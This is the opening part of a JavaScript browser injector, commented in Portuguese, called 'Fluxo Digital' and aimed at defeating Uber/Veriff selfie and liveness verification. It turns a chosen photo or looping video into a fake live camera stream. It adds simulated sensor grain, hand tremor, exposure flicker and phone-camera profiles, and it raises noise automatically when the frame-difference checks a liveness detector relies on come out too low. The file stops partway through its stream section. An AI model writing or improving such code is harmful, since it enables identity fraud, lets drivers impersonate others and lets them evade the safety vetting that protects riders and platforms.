/*!
 * ╔════════════════════════════════════════════════════════════════════════════════╗
 * ║  FLUXO DIGITAL 🔥 — Injetor de mídia viva para Uber / Veriff (ciclo 2026)   ║
 * ║  Vulgo do operador: Desenvolvedor Fluxo Digital                            ║
 * ║  Alvo de uso   : Vivaldi (Chromium) via bookmarklet / snippet / URL        ║
 * ╚════════════════════════════════════════════════════════════════════════════════╝
 *
 *  UMA única geração de código. Você injeta UMA FOTO e o script a transforma
 *  em VÍDEO contínuo (canvas → captureStream(30) → video.srcObject), com zoom,
 *  joystick de posição e mascaramento de "câmera real". Enquadramento, grão,
 *  exposição e tremor acontecem DENTRO do canvas — o <video> da página nunca
 *  recebe transform.
 *
 *  Estrutura interna (seções ═══):
 *    ═══ 0   Configuração central (PADRAO → CONFIG, fonte única da verdade)
 *    ═══ 1   Utilitários numéricos, RNG determinístico e helpers de ambiente
 *    ═══ 2   Ruído digital (grão do sensor CMOS)
 *    ═══ 3   Osciladores vivos (tremor fisiológico + micro-exposição)
 *    ═══ 4   Motor CMOS (pipeline de imagem: sensor → saída)
 *    ═══ 5   Stream (captureStream direto, zero RTCPeerConnection)
 *    ═══ 6   Rede invisível (fetch + XHR + Resposta completa)
 *    ═══ 7/8 Painel "Fluxo Digital" (CSS, DOM, joystick, zoom, faixa de ações)
 *    ═══ 9   Injetor (MutationObserver + watchdog + shadow roots + iframes)
 *    ═══ 10  API pública (window.FluxoDigital) e boot
 *
 *  Uso: bookmarklet, userscript ou <script src="fluxo-digital.js"></script>.
 *  API: window.FluxoDigital → .media() .enviar() .capturar() .zoom() .estado()
 *       window.FluxoDigital.rede.testar(url, metodo) → diz qual regra casou
 */
(function (global) {
  'use strict';

  /* ═══ 0 · CONFIGURAÇÃO ═══ */

  const PADRAO = {
    /* mídia */
    fps: 30,
    largura: 1080,           // iPhone XS selfie (1080×1920) por padrão
    altura: 1920,
    limiteSensor: 1600,      // teto do canvas do sensor (Vivaldi não gosta de 4K por quadro)
    overscan: 0.04,          // 4% de folga p/ o tremor nunca revelar borda
    jpegQualidade: 0.9,
    zoomMin: 0.6,            // permite afastar (zoom < 1) para a foto caber inteira
    zoomMax: 4,
    modoEncaixe: 'ajustar',  // 'ajustar' = foto inteira sem corte | 'preencher' = cobre o quadro
    margemPan: 0.08,         // margem de pan pequena (≈4% p/ lado) — não corta a foto em excesso

    /* Perfis de câmera de celular (tamanho do quadro de SAÍDA do stream).
       Inspirados em modelos reais para a foto sair nas proporções que o SDK de
       selfie/liveness espera. Ajustam só o FORMATO do quadro — não resolvem,
       por si sós, travamento de rede ou de fluxo. */
    perfisCamera: [
      { valor: '1280x720',  nome: '1280×720 · HD padrão (paisagem)' },
      { valor: '1280x960',  nome: '1280×960 · 4:3 (paisagem)' },
      { valor: '640x480',   nome: '640×480 · baixa (paisagem)' },
      { valor: '1920x1080', nome: '1920×1080 · Full HD (paisagem)' },
      { valor: '1080x1920', nome: '1080×1920 · iPhone XS (selfie)' },
      { valor: '720x1280',  nome: '720×1280 · Moto G (selfie)' }
    ],

    /* Qualidade automática estilo câmera de celular (iPhone XS / Galaxy J7).
       Ao injetar uma imagem, a saída é ajustada para o perfil abaixo; ao selecionar,
       a foto é enviada direto ao fluxo do SDK. */
    qualidadeAutomatica: true,       // ajusta a saída p/ proporção de celular ao injetar imagem
    perfilAutomatico: '1080x1920',   // perfil aplicado automaticamente (iPhone XS selfie)
    modeloCamera: 'iPhone XS',       // câmera simulada padrão (frontal/selfie)
    envioAutomatico: false,          // NÃO envia sozinho: fica em prévia/ajuste até clicar em Enviar
    envioAtrasoMs: 700,              // mantido p/ compatibilidade (só usado se envioAutomatico=true)

    /* sensor CMOS simulado */
    grain: 25,               // intensidade do ruído digital (±25 níveis)
    grainTiles: 6,           // pool de tiles: o padrão nunca repete em sequência
    grainTamanho: 128,
    exposicaoMin: 0.01,      // piso do globalAlpha da micro-exposição
    exposicaoMax: 0.03,      // teto

    /* movimento vivo */
    tremorMin: 8,            // px — piso da amplitude
    tremorMax: 20,           // px — teto da amplitude
    tremorSuavizacao: 0.88,  // amortecimento do passeio aleatório
    tremorGanho: 1.0,        // o auto-resgate só sobe isto

    /* salvaguardas de liveness */
    autoResgate: true,
    deltaMinimo: 0.8,        // RMS mínimo entre quadros consecutivos
    sigmaMinimo: 9,          // desvio padrão mínimo de luminância
    resgateAposFrames: 45,

    /* painel / rede */
    hudHz: 4,
    watchdogMs: 1200,
    protecaoMs: 250,         // vigia do stream: re-verifica o <video> do SDK sem repor em loop
    redeModo: 'seletivo',    // 'seletivo' | 'tudo' | 'passagem'
    modoObservacao: false,   // padrão: ativo (injeção + máscara) — o celular mostra o seletor/injetor
    vinheta: 0.14,
    endpointEnvio: '/fluxo-digital/upload',
    remotoOcultarPainel: true,   // no modo remoto, esconde o painel do celular após injetar a mídia
    gatilhos: ['capturar', 'tirar foto', 'enviar', 'continuar', 'confirmar',
               'próximo', 'próxima', 'next', 'continue', 'capture', 'upload', 'verify',
               'começar', 'comecar', 'iniciar', 'start', 'permitir', 'allow', 'concordo', 'agree']
  };

  const CONFIG = Object.assign({}, PADRAO);

  /* Versão ÚNICA do produto: o corpo de /config, o log de boot e a API
     pública (FluxoDigital.version) leem todos daqui. Antes eram três strings
     soltas ('3.0.0', '3.14.2', '2.0.0') e o SDK do Veriff compara exatamente
     essa string para decidir se a sessão avança. */
  const FD_VERSION = '3.13.0';

  /* Filtro sutil de "câmera de celular" — aparência natural no quadro enviado. */
  const FILTRO_NATURAL = 'contrast(1.03) saturate(1.04)';

  /* ══════════════════════════════════════════════════════════════════════════
     DiagnosticoPro — registro estruturado de eventos (níveis, categorias, hora).
     Cada evento tem: id, categoria, nível, horário, descrição e detalhes.
     Níveis: INFO · SUCCESS · WARNING · ERROR · CRITICAL.
     ══════════════════════════════════════════════════════════════════════════ */
  const DiagnosticoPro = {
    eventos: [],
    contadores: { INFO: 0, SUCCESS: 0, WARNING: 0, ERROR: 0, CRITICAL: 0 },
    _id: 0,
    _max: 500,

    registrar(categoria, nivel, descricao, detalhes) {
      try {
        this._id++;
        const ev = {
          id: this._id,
          categoria: categoria || 'geral',
          nivel: nivel || 'INFO',
          horario: new Date().toISOString(),
          descricao: descricao || '',
          detalhes: detalhes || null
        };
        this.eventos.push(ev);
        if (this.eventos.length > this._max) this.eventos.splice(0, this.eventos.length - this._max);
        this.contadores[ev.nivel] = (this.contadores[ev.nivel] || 0) + 1;
        return ev;
      } catch (e) { return null; }
    },

    info(c, d, t) { return this.registrar(c, 'INFO', d, t); },
    sucesso(c, d, t) { return this.registrar(c, 'SUCCESS', d, t); },
    aviso(c, d, t) { return this.registrar(c, 'WARNING', d, t); },
    erro(c, d, t) { return this.registrar(c, 'ERROR', d, t); },
    critico(c, d, t) { return this.registrar(c, 'CRITICAL', d, t); },

    resumo() {
      const erros = this.eventos.filter(function (e) {
        return e.nivel === 'ERROR' || e.nivel === 'CRITICAL';
      }).length;
      return {
        total: this.eventos.length,
        erros: erros,
        porNivel: Object.assign({}, this.contadores),
        ultimo: this.eventos.length ? this.eventos[this.eventos.length - 1] : null
      };
    },

    exportar(formato) {
      const cab = 'Fluxo Digital v' + FD_VERSION + ' — relatório de diagnóstico';
      if (formato === 'json') {
        return JSON.stringify({
          app: 'Fluxo Digital', versao: FD_VERSION,
          gerado: new Date().toISOString(),
          resumo: this.resumo(), eventos: this.eventos
        }, null, 2);
      }
      const linhas = this.eventos.map(function (e) {
        return '[' + e.nivel + '] ' + e.horario + ' · ' + e.categoria + ' · ' + e.descricao +
               (e.detalhes ? ' · ' + JSON.stringify(e.detalhes) : '');
      });
      return cab + '\n' + linhas.join('\n');
    },

    limpar() {
      this.eventos = [];
      this.contadores = { INFO: 0, SUCCESS: 0, WARNING: 0, ERROR: 0, CRITICAL: 0 };
    }
  };

  /* ═══ 1 · UTILIDADES ═══ */

  const clamp = (v, a, b) => (v < a ? a : v > b ? b : v);
  const lerp = (a, b, t) => a + (b - a) * t;
  const agoraMs = () => (global.performance ? performance.now() : Date.now());
  const umDecimal = (v) => (Math.round(v * 10) / 10).toFixed(1);
  const doisDecimais = (v) => (typeof v === 'number' ? v.toFixed(2) : '—');
  const kilo = (b) => ((b || 0) / 1024).toFixed(1) + ' kB';
  const virgula = (v, casas) => v.toFixed(casas == null ? 2 : casas).replace('.', ',');

  function criarRng(seed) {
    let s = (seed >>> 0) || 0x9e3779b9;
    return function () {
      s ^= s << 13; s >>>= 0;
      s ^= s >>> 17;
      s ^= s << 5; s >>>= 0;
      return s / 4294967296;
    };
  }

  function criarCanvas(largura, altura, leitura) {
    const c = global.document.createElement('canvas');
    c.width = Math.max(2, largura | 0);
    c.height = Math.max(2, altura | 0);
    return c;
  }

  function contexto(canvas, leitura) {
    return canvas.getContext('2d', leitura ? { willReadFrequently: true } : undefined);
  }

  function log(linha) {
    DiagnosticoPro.info('sistema', linha);
    const fd = global.FluxoDigital;
    if (fd && fd._log) fd._log(linha);
    else if (global.console) console.log('[Fluxo Digital 🔥]', linha);
  }

  /* ═══ 2 · RUÍDO DIGITAL (grão do sensor) ═══ */

  /** Campo de ruído近似 gaussiano (média de 3 uniformes): mais "CMOS" que uniforme. */
  function gerarCampoRuido(qtd, spread, rng) {
    const valores = new Float32Array(qtd);
    for (let i = 0; i < qtd; i++) {
      const g = (rng() + rng() + rng()) / 3;
      valores[i] = (g * 2 - 1) * spread;
    }
    return valores;
  }

  /**
   * Tile de grão: RGB em torno de 128 (neutro no 'overlay'), desvio = spread.
   * Canais levemente decorrelacionados → grão de luma + resíduo de crominância,
   * como sai de um sensor com remapeamento de Bayer mal equilibrado.
   */
  function criarTileRuido(tamanho, spread, rng) {
    const c = criarCanvas(tamanho, tamanho, true);
    const ctx = contexto(c, true);
    const img = ctx.createImageData(tamanho, tamanho);
    const d = img.data;
    const qtd = tamanho * tamanho;
    const rl = gerarCampoRuido(qtd, spread, rng);
    const rg = gerarCampoRuido(qtd, spread * 0.92, rng);
    const rb = gerarCampoRuido(qtd, spread * 0.84, rng);
    for (let i = 0, p = 0; i < qtd; i++, p += 4) {
      d[p] = clamp(128 + rl[i], 0, 255);
      d[p + 1] = clamp(128 + rg[i], 0, 255);
      d[p + 2] = clamp(128 + rb[i], 0, 255);
      d[p + 3] = 255;
    }
    ctx.putImageData(img, 0, 0);
    return c;
  }

  /* ═══ 3 · OSCILADORES VIVOS (tremor + exposição) ═══ */

  class OsciladorVivo {
    constructor(seed) {
      this.rng = criarRng(seed);
      this.t = 0;
      this.minAmplitude = CONFIG.tremorMin;
      this.maxAmplitude = CONFIG.tremorMax;
      this.suavizacao = CONFIG.tremorSuavizacao;
      this.ganho = CONFIG.tremorGanho;
      /* ostras incomensuráveis: 0,31 / 0,77 / 1,63 Hz — o padrão nunca fecha */
      this.ostras = [
        { f: 0.31, a: 0.52, p: this.rng() * 6.28318 },
        { f: 0.77, a: 0.30, p: this.rng() * 6.28318 },
        { f: 1.63, a: 0.18, p: this.rng() * 6.28318 }
      ];
      this.passeio = 0;
      this.rampa = 0.55;
      this.camaraExposicao = 0;
      this.camaraAlvo = 0;
      this.amplitude = 0;
      this.x = 0; this.y = 0;
      this.alpha = (CONFIG.exposicaoMin + CONFIG.exposicaoMax) / 2;
    }

    /** Um passo do mundo (dt em segundos). Escreve x, y, amplitude e alpha. */
    passo(dt) {
      this.t += dt;

      /* (a) a amplitude "respira" dentro de [8, 20] px — nem sempre no teto */
      this.rampa = clamp(
        this.rampa + (this.rng() * 2 - 1) * 0.05 + (0.55 - this.rampa) * 0.02, 0, 1
      );
      const respiracao = 0.5 + 0.5 * Math.sin(this.t * 0.7);
      const mistura = clamp(this.rampa * 0.7 + respiracao * 0.3, 0, 1);
      const amp = lerp(this.minAmplitude, this.maxAmplitude, mistura) * this.ganho;
      this.amplitude = amp;

      /* (b) tremor de mão = ostras suaves + passeio aleatório amortecido */
      let ostras = 0, peso = 0;
      for (let i = 0; i < this.ostras.length; i++) {
        const o = this.ostras[i];
        ostras += Math.sin(this.t * o.f * 6.28318 + o.p) * o.a;
        peso += o.a;
      }
      ostras /= peso || 1;                                     /* ≈ [-1, 1] */

      this.passeio += (this.rng() * 2 - 1) * 0.5;
      this.passeio *= this.suavizacao;
      const passeio = clamp(this.passeio / 2.2, -1, 1);

      const bruto = clamp(ostras * 0.62 + passeio * 0.38, -1.05, 1.05);
      this.x = bruto * amp;
      this.y = clamp(bruto * 0.82 + ostras * 0.18, -1.05, 1.05) * amp * 0.85;

      /* (c) micro-exposição: alvo aleatório seguido devagar, sempre na banda */
      this.camaraAlvo = clamp(this.camaraAlvo + (this.rng() * 2 - 1) * 0.14, -1, 1);
      this.camaraExposicao += (this.camaraAlvo - this.camaraExposicao) * 0.055;
      const osc = 0.5 + 0.5 * Math.sin(this.t * 1.9 + 1.1);
      const u = clamp(0.5 + this.camaraExposicao * 0.5 + (osc - 0.5) * 0.34, 0, 1);
      this.alpha = lerp(CONFIG.exposicaoMin, CONFIG.exposicaoMax, u);
    }
  }

  /* ═══ 4 · MOTOR CMOS (o pipeline de imagem) ═══ */

  /* True enquanto só há o placeholder — o SDK NÃO recebe o stream até haver mídia real. */
  let aguardandoMidia = true;

  class MotorCMOS {
    constructor() {
      this.largura = CONFIG.largura;
      this.altura = CONFIG.altura;
      this.oscilador = new OsciladorVivo((Math.random() * 1e9) | 0);

      this.base = criarCanvas(2, 2);        this.baseCtx = contexto(this.base);
      this.sensor = criarCanvas(2, 2);      this.sensorCtx = contexto(this.sensor);
      this.saida = criarCanvas(this.largura, this.altura);
      this.saidaCtx = contexto(this.saida);

      this.tiles = [];
      this.padroes = [];
      this.tileIndice = 0;

      this.analise = criarCanvas(48, 27, true);
      this.analiseCtx = contexto(this.analise, true);
      this.luminanciaAnterior = null;

      this.fonte = null;
      this.frame = 0;
      this.ultimoT = agoraMs();
      this._tFps = this.ultimoT;
      this.fps = 0;
      this.delta = null;
      this.sigma = 0;
      this.frouxo = 0;
      this.filtro = 'none';
      this.panX = 0;                        /* -1..1 (joystick) */
      this.panY = 0;
      this.zoom = 1;
      this.rotacao = 0;                      /* graus: 0/90/180/270 */
      this.vinheta = null;

      this.montarTiles();
      this.montarFontePlaceholder();
    }

    /* ── pool de tiles de ruído ── */
    montarTiles() {
      const rng = criarRng(0xc0ffee ^ (CONFIG.grain * 2654435761));
      this.tiles = [];
      this.padroes = [];
      for (let i = 0; i < CONFIG.grainTiles; i++) {
        const tile = criarTileRuido(CONFIG.grainTamanho, CONFIG.grain, rng);
        this.tiles.push(tile);
        try { this.padroes.push(this.sensorCtx.createPattern(tile, 'repeat')); }
        catch (e) { this.padroes.push(null); }
      }
    }

    /* ── placeholder: o stream nunca nasce morto ── */
    montarFontePlaceholder() {
      const w = Math.min(CONFIG.limiteSensor, 1280);
      const h = Math.round(w * 0.625);
      this.base.width = w; this.base.height = h;
      this.sensor.width = w; this.sensor.height = h;

      const ctx = this.baseCtx;
      const g = ctx.createLinearGradient(0, 0, w, h);
      g.addColorStop(0, '#1b2430');
      g.addColorStop(0.55, '#2c3a4b');
      g.addColorStop(1, '#141b24');
      ctx.fillStyle = g; ctx.fillRect(0, 0, w, h);

      const r = ctx.createRadialGradient(w * 0.5, h * 0.42, 10, w * 0.5, h * 0.42, w * 0.6);
      r.addColorStop(0, 'rgba(255,255,255,.14)');
      r.addColorStop(1, 'rgba(0,0,0,0)');
      ctx.fillStyle = r; ctx.fillRect(0, 0, w, h);

      ctx.strokeStyle = 'rgba(255,255,255,.05)';
      ctx.lineWidth = 1;
      for (let x = 0; x < w; x += 64) { ctx.beginPath(); ctx.moveTo(x, 0); ctx.lineTo(x, h); ctx.stroke(); }
      for (let y = 0; y < h; y += 64) { ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(w, y); ctx.stroke(); }

      ctx.textAlign = 'center';
      ctx.fillStyle = 'rgba(233,240,250,.55)';
      ctx.font = '600 ' + Math.round(h * 0.055) + 'px system-ui, sans-serif';
      ctx.fillText('Fluxo Digital 🔥', w / 2, h * 0.48);
      ctx.fillStyle = 'rgba(233,240,250,.35)';
      ctx.font = '400 ' + Math.round(h * 0.032) + 'px system-ui, sans-serif';
      ctx.fillText('escolha uma foto ou um vídeo', w / 2, h * 0.58);

      this.fonte = { tipo: 'placeholder', el: null, nome: 'sensor de espera', largura: w, altura: h };
      aguardandoMidia = true;
    }

    /** Aceita File/Blob, <img>, <video>, MediaStream ou URL. */
    async usarFonte(entrada) {
      let el = null, url = null, nome = 'midia';

      if (typeof entrada === 'string') {
        url = entrada;
        nome = String(entrada).split('/').pop() || 'url';
        el = await carregarImagem(entrada);
      } else if (entrada instanceof HTMLImageElement) {
        el = entrada;
      } else if (entrada instanceof HTMLVideoElement) {
        el = entrada;
      } else if (entrada instanceof MediaStream) {
        const v = global.document.createElement('video');
        v.srcObject = entrada; v.muted = true; v.playsInline = true;
        await aguardarMetadata(v);
        el = v;
      } else if (entrada instanceof Blob) {
        const tipo = entrada.type || '';
        nome = entrada.name || 'midia';
        url = global.URL.createObjectURL(entrada);
        el = tipo.indexOf('video') === 0
          ? await carregarVideo(url)
          : await carregarImagem(url);
      }
      if (!el) throw new Error('mídia não reconhecida');

      if (el instanceof HTMLVideoElement) {
        /* vídeo curto em loop contínuo: nunca há "fim de clipe" para o SDK ver */
        el.loop = true; el.muted = true; el.playsInline = true; el.autoplay = true;
        el.setAttribute('loop', ''); el.setAttribute('muted', ''); el.setAttribute('playsinline', '');
        try { await el.play(); } catch (e) { /* gesto restrito: o pump tenta de novo */ }
        el.addEventListener('ended', function () {
          this.currentTime = 0;
          this.play().catch(function () {});
        });
        await aguardarMetadata(el);
        this.fonte = {
          tipo: 'video', el: el, nome: nome,
          largura: el.videoWidth || CONFIG.largura,
          altura: el.videoHeight || CONFIG.altura
        };
      } else {
        this.fonte = {
          tipo: 'imagem', el: el, nome: nome,
          largura: el.naturalWidth || el.videoWidth || CONFIG.largura,
          altura: el.naturalHeight || el.videoHeight || CONFIG.altura
        };
      }

      this._montarSensor();
      this.panX = 0; this.panY = 0; this.zoom = 1;
      /* NÃO injeta no SDK ainda — fica em prévia/ajuste até o envio pelo PC */
      log((this.fonte.tipo === 'video' ? '🎬 [1/5] vídeo carregado' : '📷 [1/5] foto selecionada') +
          ': ' + nome + ' · ' + this.fonte.largura + '×' + this.fonte.altura +
          (this.fonte.tipo === 'video' ? ' · loop contínuo (áudio mudo)' : ' · imagem'));
      return this.fonte;
    }

    /** Dimensiona o canvas do sensor encaixando a mídia (cover) até o limite. */
    _montarSensor() {
      const f = this.fonte;
      const origemW = f.largura || CONFIG.largura;
      const origemH = f.altura || CONFIG.altura;
      const escala = Math.min(1, CONFIG.limiteSensor / Math.max(origemW, origemH));
      const w = Math.max(64, Math.round(origemW * escala));
      const h = Math.max(64, Math.round(origemH * escala));
      const mudou = this.sensor.width !== w || this.sensor.height !== h;
      if (mudou) {
        this.sensor.width = w; this.sensor.height = h;
        this.base.width = w; this.base.height = h;
        const self = this;
        this.padroes = this.tiles.map(function (t) {
          try { return self.sensorCtx.createPattern(t, 'repeat'); } catch (e) { return null; }
        });
      }
      this._desenharFonteNoBase();
    }

    /** Desenha a mídia (cover) no canvas-base, em resolução de sensor. */
    _desenharFonteNoBase() {
      const f = this.fonte;
      if (!f) return false;
      const ctx = this.baseCtx;
      const W = this.base.width, H = this.base.height;
      let sw = 0, sh = 0;

      if (f.tipo === 'video') {
        const v = f.el;
        if (!v || !v.videoWidth) return false;
        sw = v.videoWidth; sh = v.videoHeight;
      } else if (f.tipo === 'imagem') {
        sw = f.el.naturalWidth; sh = f.el.naturalHeight;
        if (!sw || !sh) return false;
      } else {
        return true;   /* placeholder já vem pronto */
      }

      const k = Math.max(W / sw, H / sh);
      const sx = (sw - W / k) / 2;
      const sy = (sh - H / k) / 2;
      ctx.globalCompositeOperation = 'source-over';
      ctx.globalAlpha = 1;
      ctx.drawImage(f.el, sx, sy, W / k, H / k, 0, 0, W, H);
      return true;
    }

    /* ── um quadro completo ── */
    desenhar() {
      const W = this.sensor.width, H = this.sensor.height;
      const OW = this.saida.width, OH = this.saida.height;
      const t = agoraMs();
      const dt = clamp((t - this.ultimoT) / 1000, 0.001, 0.25);
      this.ultimoT = t;
      this.frame++;

      const osc = this.oscilador;
      osc.passo(dt);

      /* (1) fonte no canvas-base — vídeo a cada quadro, imagem fica cacheada */
      if (this.fonte && this.fonte.tipo === 'video') this._desenharFonteNoBase();

      /* (2) PASSAGEM DO SENSOR: mídia + grão + exposição, em resolução nativa,
             ANTES de qualquer escalonamento de zoom (o grão é do sensor) */
      const sctx = this.sensorCtx;
      sctx.globalCompositeOperation = 'source-over';
      sctx.globalAlpha = 1;
      sctx.drawImage(this.base, 0, 0, W, H);

      if (this.fabricaPendente) { this.fabricaPendente = false; this.montarTiles(); }

      if (CONFIG.grain > 0 && this.tiles.length) {
        this.tileIndice = (this.tileIndice + 1 + ((Math.random() * 3) | 0)) % this.tiles.length;
        const pat = this.padroes[this.tileIndice] || null;
        const g = CONFIG.grainTamanho;
        const rx = -((Math.random() * g) | 0);
        const ry = -((Math.random() * g) | 0);
        sctx.save();
        sctx.globalCompositeOperation = 'overlay';
        sctx.translate(rx, ry);
        sctx.fillStyle = pat || this.tiles[this.tileIndice];
        sctx.fillRect(-rx, -ry, W + g, H + g);
        sctx.restore();
      }

      /* micro-exposição: overlay branco com globalAlpha em [0.01, 0.03] */
      sctx.globalCompositeOperation = 'source-over';
      sctx.globalAlpha = osc.alpha;
      sctx.fillStyle = '#ffffff';
      sctx.fillRect(0, 0, W, H);
      sctx.globalAlpha = 1;

      /* (3) PASSAGEM ÓPTICA: enquadramento + zoom + rotação + tremor de mão */
      const octx = this.saidaCtx;
      octx.setTransform(1, 0, 0, 1, 0, 0);
      octx.filter = this.filtro === 'none' ? FILTRO_NATURAL : this.filtro;
      octx.imageSmoothingEnabled = true;
      octx.imageSmoothingQuality = 'high';
      octx.fillStyle = '#0d1219';
      octx.fillRect(0, 0, OW, OH);

      const rot = ((this.rotacao || 0) % 360 + 360) % 360;   // 0/90/180/270
      const rot90 = rot === 90 || rot === 270;
      const Wr = rot90 ? H : W;   // dimensões efetivas do sensor após rotação
      const Hr = rot90 ? W : H;

      const encaixe = CONFIG.modoEncaixe === 'preencher'
        ? Math.max(OW / Wr, OH / Hr)      // corta para cobrir o quadro
        : Math.min(OW / Wr, OH / Hr);     // foto inteira — não começa estourada
      const folga = 1 + CONFIG.overscan;           // respiro p/ o tremor nunca revelar borda
      // Margem de pan PEQUENA: sobe a escala só o necessário p/ o joystick ter
      // folga nos dois eixos, sem cortar ~22% da foto a cada enquadramento.
      const margemPan = 1 + (CONFIG.margemPan || 0.08);
      const escalaBase = this.zoom * Math.max(encaixe * folga, Math.max(OW / Wr, OH / Hr) * margemPan);
      const excedenteX = Math.max(0, Wr * escalaBase - OW);
      const excedenteY = Math.max(0, Hr * escalaBase - OH);
      const panX = -this.panX * (excedenteX / 2);
      const panY = -this.panY * (excedenteY / 2);
      const tx = clamp(panX + osc.x, -excedenteX / 2 - 1, excedenteX / 2 + 1);
      const ty = clamp(panY + osc.y, -excedenteY / 2 - 1, excedenteY / 2 + 1);

      octx.save();
      octx.translate(OW / 2, OH / 2);
      if (rot) octx.rotate(rot * Math.PI / 180);
      octx.translate(tx, ty);
      octx.scale(escalaBase, escalaBase);
      octx.translate(-W / 2, -H / 2);
      octx.drawImage(this.sensor, 0, 0);
      octx.restore();

      octx.filter = 'none';

      /* vinheta de lente (gradiente cacheado por tamanho) */
      if (CONFIG.vinheta > 0) {
        if (!this.vinheta || this._vW !== OW || this._vH !== OH) {
          const g = octx.createRadialGradient(
            OW / 2, OH / 2, Math.min(OW, OH) * 0.34,
            OW / 2, OH / 2, Math.max(OW, OH) * 0.72
          );
          g.addColorStop(0, 'rgba(0,0,0,0)');
          g.addColorStop(1, 'rgba(0,0,0,1)');
          this.vinheta = g; this._vW = OW; this._vH = OH;
        }
        octx.globalAlpha = CONFIG.vinheta;
        octx.fillStyle = this.vinheta;
        octx.fillRect(0, 0, OW, OH);
        octx.globalAlpha = 1;
      }

      /* (4) métricas + auto-resgate */
      if (this.frame % 3 === 0) this.medir();
      if (CONFIG.autoResgate) this.resgatar();

      const agora = agoraMs();
      const dts = Math.max(1, agora - this._tFps);
      this._tFps = agora;
      const instantaneo = 1000 / dts;
      this.fps = this.fps ? this.fps * 0.88 + instantaneo * 0.12 : instantaneo;
      return true;
    }

    /** Δ entre quadros (anti-frame-estático) e σ de luminância (anti-imagem chapada). */
    medir() {
      const AW = 64, AH = 64;
      try {
        if (this.analise.width !== AW || this.analise.height !== AH) {
          this.analise.width = AW; this.analise.height = AH;
          this.analiseCtx = contexto(this.analise, true);
        }
        const W = this.sensor.width, H = this.sensor.height;
        const cw = Math.min(AW, W), ch = Math.min(AH, H);
        const sx = Math.max(0, ((W - cw) / 2) | 0), sy = Math.max(0, ((H - ch) / 2) | 0);
        /* recorte 1:1 do sensor (sem reduzir): reduzir tudo a 48×27 zerava o Δ do grão */
        this.analiseCtx.drawImage(this.sensor, sx, sy, cw, ch, 0, 0, cw, ch);
        const d = this.analiseCtx.getImageData(0, 0, cw, ch).data;
        const n = cw * ch;
        if (!this._lumbuf || this._lumbuf.length !== n) this._lumbuf = new Float32Array(n);
        const lum = this._lumbuf;
        let soma = 0, soma2 = 0;
        for (let i = 0, k = 0; k < n; i += 4, k++) {
          const l = 0.299 * d[i] + 0.587 * d[i + 1] + 0.114 * d[i + 2];
          lum[k] = l; soma += l; soma2 += l * l;
        }
        const media = soma / n;
        this.sigma = Math.sqrt(Math.max(0, soma2 / n - media * media));

        const ant = this.luminanciaAnterior;
        if (ant && ant.length === n) {
          let sq = 0;
          for (let k = 0; k < n; k++) { const dif = lum[k] - ant[k]; sq += dif * dif; }
          this.delta = Math.sqrt(sq / n);
        }
        if (!this.luminanciaAnterior || this.luminanciaAnterior.length !== n) this.luminanciaAnterior = new Float32Array(n);
        this.luminanciaAnterior.set(lum);
      } catch (e) { /* canvas ilegível: segue o baile */ }
    }

    /** Se o quadro ficou "mudo", sobe grão/amplitude. Se o histograma achatar, estica. */
    resgatar() {
      if (this.delta !== null && this.delta < CONFIG.deltaMinimo) {
        this.frouxo++;
        if (this.frouxo >= CONFIG.resgateAposFrames) {
          this.frouxo = 0;
          if (CONFIG.grain < 48) {
            CONFIG.grain = Math.min(48, CONFIG.grain + 3);
            this.fabricaPendente = true;   /* reconstrói os tiles no próximo quadro, fora da medição */
            log('Fluxo Digital · resgate: Δ ' + doisDecimais(this.delta) + ' → grão ' + CONFIG.grain + '.');
          } else if (this.oscilador.ganho < 1.45) {
            this.oscilador.ganho = Math.min(1.45, this.oscilador.ganho * 1.1);
            log('Fluxo Digital · resgate: tremor → ×' + doisDecimais(this.oscilador.ganho) + '.');
          }
        }
      } else {
        this.frouxo = 0;
      }

      if (this.sigma && this.sigma < CONFIG.sigmaMinimo) {
        const alvo = 'contrast(' + (1 + (CONFIG.sigmaMinimo - this.sigma) * 0.035).toFixed(3) + ') saturate(1.03)';
        if (alvo !== this.filtro) {
          this.filtro = alvo;
          log('Fluxo Digital · resgate: σ ' + doisDecimais(this.sigma) + ' → contraste esticado.');
        }
      } else if (this.filtro !== 'none') {
        this.filtro = 'none';
      }
    }

    /** Captura exatamente o bitmap que está no ar — o mesmo do stream. */
    quadro(qualidade) {
      const self = this;
      const q = qualidade || CONFIG.jpegQualidade;
      return new Promise(function (resolver) {
        let pronto = false;
        /* Todo blob com corpo entra no cofre: se o próximo export falhar por
           canvas contaminado, o envio ainda sobe uma imagem de verdade em vez
           de um JPEG de 0 byte — que o Veriff lê como "mídia vazia". */
        const guardar = function (b) {
          if (b && b.size) self._ultimoBom = b;
          return b;
        };
        const entregar = function (b) {
          if (pronto) return;
          const valido = (b && b.size) ? b : (self._ultimoBom || null);
          pronto = true;
          resolver(valido && valido.size ? valido : new Blob([], { type: 'image/jpeg' }));
        };
        try {
          self.saida.toBlob(function (b) { entregar(guardar(b)); }, 'image/jpeg', q);
        } catch (e) { /* canvas contaminado (tainted) ou sem contexto */ }
        /* fallback: nunca deixa a promise pendurada (o enviar() não trava) */
        setTimeout(function () {
          if (pronto) return;
          try {
            const url = self.saida.toDataURL('image/jpeg', q);
            const bin = atob((url.split(',')[1] || ''));
            const arr = new Uint8Array(bin.length);
            for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
            entregar(guardar(new Blob([arr], { type: 'image/jpeg' })));
          } catch (e2) {
            entregar(null);               /* cai no _ultimoBom, se houver */
          }
        }, 400);
      });
    }

    redimensionar(largura, altura) {
      this.saida.width = Math.max(160, largura | 0);
      this.saida.height = Math.max(120, altura | 0);
      this.vinheta = null;
    }
  }

  function carregarImagem(url) {
    return new Promise(function (resolver, rejeita) {
      const img = new Image();
      img.crossOrigin = 'anonymous';
      img.decoding = 'async';
      img.onload = function () { resolver(img); };
      img.onerror = function () { rejeita(new Error('imagem inválida')); };
      img.src = url;
    });
  }

  function carregarVideo(url) {
    return new Promise(function (resolver, rejeita) {
      const v = global.document.createElement('video');
      v.muted = true; v.loop = true; v.playsInline = true; v.autoplay = true; v.preload = 'auto';
      v.addEventListener('loadeddata', function () { resolver(v); }, { once: true });
      v.addEventListener('error', function () { rejeita(new Error('vídeo inválido')); }, { once: true });
      v.src = url;
      v.load();
    });
  }

  function aguardarMetadata(video) {
    return new Promise(function (resolver) {
      if (video.readyState >= 1) return resolver();
      video.addEventListener('loadedmetadata', function () { resolver(); }, { once: true });
      setTimeout(resolver, 1500);
    });
  }

  /* ═══ 5 · STREAM — direto, sem RTCPeerConnection ═══ */

  const Stream = {
    stream: null,
    trilha: null,
